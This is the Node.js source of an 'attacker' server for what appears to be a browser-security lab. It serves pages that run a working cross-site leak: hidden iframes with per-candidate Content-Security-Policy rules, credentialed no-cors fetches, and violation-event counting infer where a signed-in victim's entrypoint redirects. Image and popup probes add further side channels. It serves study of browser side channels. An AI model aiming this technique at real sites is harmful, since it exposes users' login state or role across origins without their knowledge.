const http = require("http");

const PORT = Number(process.env.PORT || 3000);
const TARGETS = {
  guest: "http://guest.lab08.test:8080",
  user: "http://user.lab08.test:8080",
  admin: "http://admin.lab08.test:8080",
  landing: "http://landing.lab08.test:8080"
};
const LOCAL_TARGETS = {
  guest: "http://127.0.0.1:5208",
  user: "http://127.0.0.1:5308",
  admin: "http://127.0.0.1:5408",
  landing: "http://127.0.0.1:5508"
};
const TARGET_KEYS = Object.keys(TARGETS);

function html(body, extraHeaders = {}) {
  return {
    status: 200,
    headers: {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      "X-Content-Type-Options": "nosniff",
      ...extraHeaders
    },
    body
  };
}

function probeScript() {
  return `
    async function wait(ms) {
      return new Promise((resolve) => setTimeout(resolve, ms));
    }

    window.runCspProbe = async function runCspProbe(victimUrl) {
      const startedAt = performance.now();
      const violations = [];
      const handler = (event) => {
        violations.push({
          blockedURI: event.blockedURI,
          effectiveDirective: event.effectiveDirective,
          violatedDirective: event.violatedDirective,
          disposition: event.disposition,
          originalPolicy: event.originalPolicy,
          elapsedMs: performance.now() - startedAt
        });
      };
      document.addEventListener("securitypolicyviolation", handler);
      let fetchOutcome = "pending";
      let errorName = null;
      try {
        await fetch(victimUrl, {
          mode: "no-cors",
          credentials: "include",
          cache: "no-store",
          redirect: "follow"
        });
        fetchOutcome = "resolved";
      } catch (error) {
        fetchOutcome = "rejected";
        errorName = error && error.name ? error.name : String(error);
      }
      await wait(75);
      document.removeEventListener("securitypolicyviolation", handler);
      return {
        surface: "csp-fetch-connect-src",
        directive: "connect-src",
        browserAction: "fetch no-cors with redirect follow",
        fetchOutcome,
        errorName,
        violations,
        elapsedMs: performance.now() - startedAt
      };
    };

    window.runResourceProbe = async function runResourceProbe(victimUrl) {
      const startedAt = performance.now();
      return new Promise((resolve) => {
        const img = new Image();
        let settled = false;
        const finish = (eventName) => {
          if (settled) return;
          settled = true;
          img.remove();
          resolve({
            surface: "resource-image-event",
            browserAction: "Image() load through redirect",
            eventName,
            elapsedMs: performance.now() - startedAt
          });
        };
        img.onload = () => finish("load");
        img.onerror = () => finish("error");
        img.referrerPolicy = "no-referrer";
        img.src = victimUrl;
        document.body.appendChild(img);
        setTimeout(() => finish("timeout"), 2500);
      });
    };

    window.runPopupProbe = async function runPopupProbe(victimUrl) {
      const startedAt = performance.now();
      const popup = window.open(victimUrl, "_blank", "noopener=false,width=360,height=240");
      await wait(500);
      let closed = null;
      let openerReadable = null;
      let locationReadable = null;
      let locationError = null;
      try {
        closed = popup ? popup.closed : null;
      } catch (error) {
        closed = "error";
      }
      try {
        openerReadable = popup ? popup.opener === window : null;
      } catch (error) {
        openerReadable = "error";
      }
      try {
        locationReadable = popup ? String(popup.location.href) : null;
      } catch (error) {
        locationReadable = false;
        locationError = error && error.name ? error.name : String(error);
      }
      try {
        if (popup && !popup.closed) popup.close();
      } catch (error) {
        // Closing a cross-origin popup may fail in some browsers; ignore for measurement.
      }
      return {
        surface: "navigation-popup-window",
        browserAction: "window.open to victim redirect endpoint",
        closed,
        openerReadable,
        locationReadable,
        locationError,
        elapsedMs: performance.now() - startedAt
      };
    };
  `;
}

function summarizeCp2Rows(rows) {
  const scores = Object.fromEntries(TARGET_KEYS.map((key) => [key, 0]));
  const raw = Array.isArray(rows) ? rows : [];
  for (const row of raw) {
    if (!TARGET_KEYS.includes(row.allow)) continue;
    const signal = row.signal || {};
    const violations = Array.isArray(signal.violations) ? signal.violations : [];
    if (violations.length === 0) {
      scores[row.allow] += 1;
    }
  }
  const ranked = Object.entries(scores).sort((a, b) => b[1] - a[1]);
  const winner = ranked[0] || ["unknown", 0];
  const runnerUp = ranked[1] || ["unknown", 0];
  const totalRounds = raw.filter((row) => row.allow === "guest").length || 0;
  const confident = winner[1] > 0 && winner[1] > runnerUp[1];
  return {
    inferredTarget: confident ? winner[0] : "unknown",
    confidence: totalRounds > 0 ? winner[1] / totalRounds : 0,
    noise: totalRounds > 0 ? Math.max(0, totalRounds - winner[1]) / totalRounds : 1,
    scores,
    samples: totalRounds,
    rows: raw.length
  };
}

function cp2Page() {
  const targetsJson = JSON.stringify(TARGET_KEYS);
  const localTargetsJson = JSON.stringify(LOCAL_TARGETS);
  const internalTargetsJson = JSON.stringify(TARGETS);
  return html(`<!doctype html>
    <html>
      <head>
        <meta charset="utf-8">
        <title>Lab08 CP2 Attacker</title>
        <style>
          body { font-family: system-ui, sans-serif; max-width: 980px; margin: 32px auto; line-height: 1.5; }
          button, input { font: inherit; padding: 6px 10px; }
          table { border-collapse: collapse; width: 100%; margin-top: 16px; }
          th, td { border: 1px solid #ddd; padding: 6px 8px; text-align: left; vertical-align: top; }
          code, pre { background: #f4f4f4; border-radius: 4px; padding: 2px 4px; }
          pre { overflow: auto; padding: 12px; }
          .panel { border: 1px solid #ddd; border-radius: 6px; padding: 16px; margin: 16px 0; }
          .muted { color: #555; }
        </style>
      </head>
      <body>
        <h1>Lab08 CP2 Attacker</h1>
        <div class="panel">
          <label for="samples">Samples</label>
          <input id="samples" type="number" min="1" max="50" value="10">
          <button id="run" type="button">Run attacker experiment</button>
          <p class="muted">Sign in on the victim site first. This attacker page only probes the victim entrypoint with browser credentials and observes browser-exposed signals.</p>
        </div>
        <div class="panel">
          <h2>Attacker-observed result</h2>
          <p><strong>Inferred target:</strong> <code id="inferred">not run</code></p>
          <p><strong>Confidence:</strong> <code id="confidence">0</code></p>
          <p><strong>Noise:</strong> <code id="noise">0</code></p>
          <pre id="scores">{}</pre>
        </div>
        <div class="panel">
          <h2>Raw attacker-observed signals</h2>
          <table>
            <thead>
              <tr><th>Sample</th><th>Policy allows</th><th>Fetch</th><th>Violations</th><th>Blocked URI</th></tr>
            </thead>
            <tbody id="rows"></tbody>
          </table>
        </div>
        <div class="panel">
          <h2>Validation / not attacker-visible</h2>
          <p>Ground truth must be checked separately after the experiment. This page does not read observer logs, server logs, debug events, HAR, proxy logs, or Playwright network data.</p>
        </div>
        <script>
          const TARGETS = ${targetsJson};
          const LOCAL_TARGET_URLS = ${localTargetsJson};
          const INTERNAL_TARGET_URLS = ${internalTargetsJson};
          const targetUrls = location.hostname === "127.0.0.1" || location.hostname === "localhost"
            ? LOCAL_TARGET_URLS
            : INTERNAL_TARGET_URLS;
          const victimUrl = location.hostname === "127.0.0.1" || location.hostname === "localhost"
            ? "http://127.0.0.1:5008/"
            : "http://victim.lab08.test:8080/";

          function summarize(rows) {
            const scores = Object.fromEntries(TARGETS.map((key) => [key, 0]));
            for (const row of rows) {
              const violations = Array.isArray(row.signal.violations) ? row.signal.violations : [];
              if (violations.length === 0) {
                scores[row.allow] += 1;
              }
            }
            const ranked = Object.entries(scores).sort((a, b) => b[1] - a[1]);
            const winner = ranked[0] || ["unknown", 0];
            const runnerUp = ranked[1] || ["unknown", 0];
            const sampleCount = rows.filter((row) => row.allow === "guest").length;
            const confident = winner[1] > 0 && winner[1] > runnerUp[1];
            return {
              inferredTarget: confident ? winner[0] : "unknown",
              confidence: sampleCount > 0 ? winner[1] / sampleCount : 0,
              noise: sampleCount > 0 ? Math.max(0, sampleCount - winner[1]) / sampleCount : 1,
              scores
            };
          }

          async function runSingleProbe(allow, rid) {
            const frame = document.createElement("iframe");
            frame.hidden = true;
            frame.src = "/probe-csp.html?allow=" + encodeURIComponent(allow);
            document.body.appendChild(frame);
            await new Promise((resolve, reject) => {
              frame.onload = resolve;
              frame.onerror = reject;
              setTimeout(() => reject(new Error("probe frame timeout")), 3000);
            });
            const signal = await frame.contentWindow.runCspProbe(victimUrl + "?rid=" + encodeURIComponent(rid));
            frame.remove();
            return signal;
          }

          function render(rows, summary) {
            document.getElementById("inferred").textContent = summary.inferredTarget;
            document.getElementById("confidence").textContent = summary.confidence.toFixed(2);
            document.getElementById("noise").textContent = summary.noise.toFixed(2);
            document.getElementById("scores").textContent = JSON.stringify(summary.scores, null, 2);
            const tbody = document.getElementById("rows");
            tbody.textContent = "";
            for (const row of rows) {
              const tr = document.createElement("tr");
              const violations = Array.isArray(row.signal.violations) ? row.signal.violations : [];
              const blocked = violations.map((violation) => violation.blockedURI || "").join(", ");
              for (const value of [row.sample, row.allow, row.signal.fetchOutcome, violations.length, blocked]) {
                const td = document.createElement("td");
                td.textContent = String(value);
                tr.appendChild(td);
              }
              tbody.appendChild(tr);
            }
          }

          document.getElementById("run").addEventListener("click", async () => {
            const count = Math.max(1, Math.min(50, Number(document.getElementById("samples").value) || 10));
            const rows = [];
            document.getElementById("run").disabled = true;
            try {
              for (let sample = 0; sample < count; sample += 1) {
                for (const allow of TARGETS) {
                  const rid = "cp2-" + sample + "-" + allow + "-" + Date.now();
                  const signal = await runSingleProbe(allow, rid);
                  rows.push({ sample, allow, signal });
                  render(rows, summarize(rows));
                }
              }
            } finally {
              document.getElementById("run").disabled = false;
            }
          });
        </script>
      </body>
    </html>`);
}

function handle(req, res) {
  const url = new URL(req.url, "http://attacker.lab08.test");

  if (url.pathname === "/health") {
    res.writeHead(200, {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store"
    });
    res.end(JSON.stringify({ ok: true, service: "attacker" }));
    return;
  }

  if (url.pathname === "/" || url.pathname === "/cp2") {
    const page = cp2Page();
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/probe-csp.html") {
    const allow = url.searchParams.get("allow") || "landing";
    const allowedTargets = [
      TARGETS[allow] || TARGETS.landing,
      LOCAL_TARGETS[allow] || LOCAL_TARGETS.landing
    ].join(" ");
    const targetSources = [
      ...Object.values(TARGETS),
      ...Object.values(LOCAL_TARGETS)
    ].join(" ");
    const policy = [
      "default-src 'self'",
      `connect-src 'self' http://victim.lab08.test:8080 http://127.0.0.1:5008 http://localhost:5008 ${allowedTargets}`,
      `img-src 'self' http://victim.lab08.test:8080 http://127.0.0.1:5008 http://localhost:5008 ${targetSources}`,
      "script-src 'unsafe-inline'",
      "base-uri 'none'",
      "form-action 'self'"
    ].join("; ");
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 CSP Probe</title></head>
        <body>
          <h1>Lab08 CSP Probe</h1>
          <script>${probeScript()}</script>
        </body>
      </html>`, {
      "Content-Security-Policy": policy
    });
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/probe.html") {
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 Probe</title></head>
        <body>
          <h1>Lab08 Probe</h1>
          <script>${probeScript()}</script>
        </body>
      </html>`);
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  res.writeHead(404, {
    "Content-Type": "text/plain; charset=utf-8",
    "Cache-Control": "no-store"
  });
  res.end("not found\n");
}

function createServer() {
  return http.createServer(handle);
}

if (require.main === module) {
  createServer().listen(PORT, () => {
    console.log(`lab08 attacker listening on ${PORT}`);
  });
}

module.exports = {
  createServer,
  handle,
  summarizeCp2Rows
};
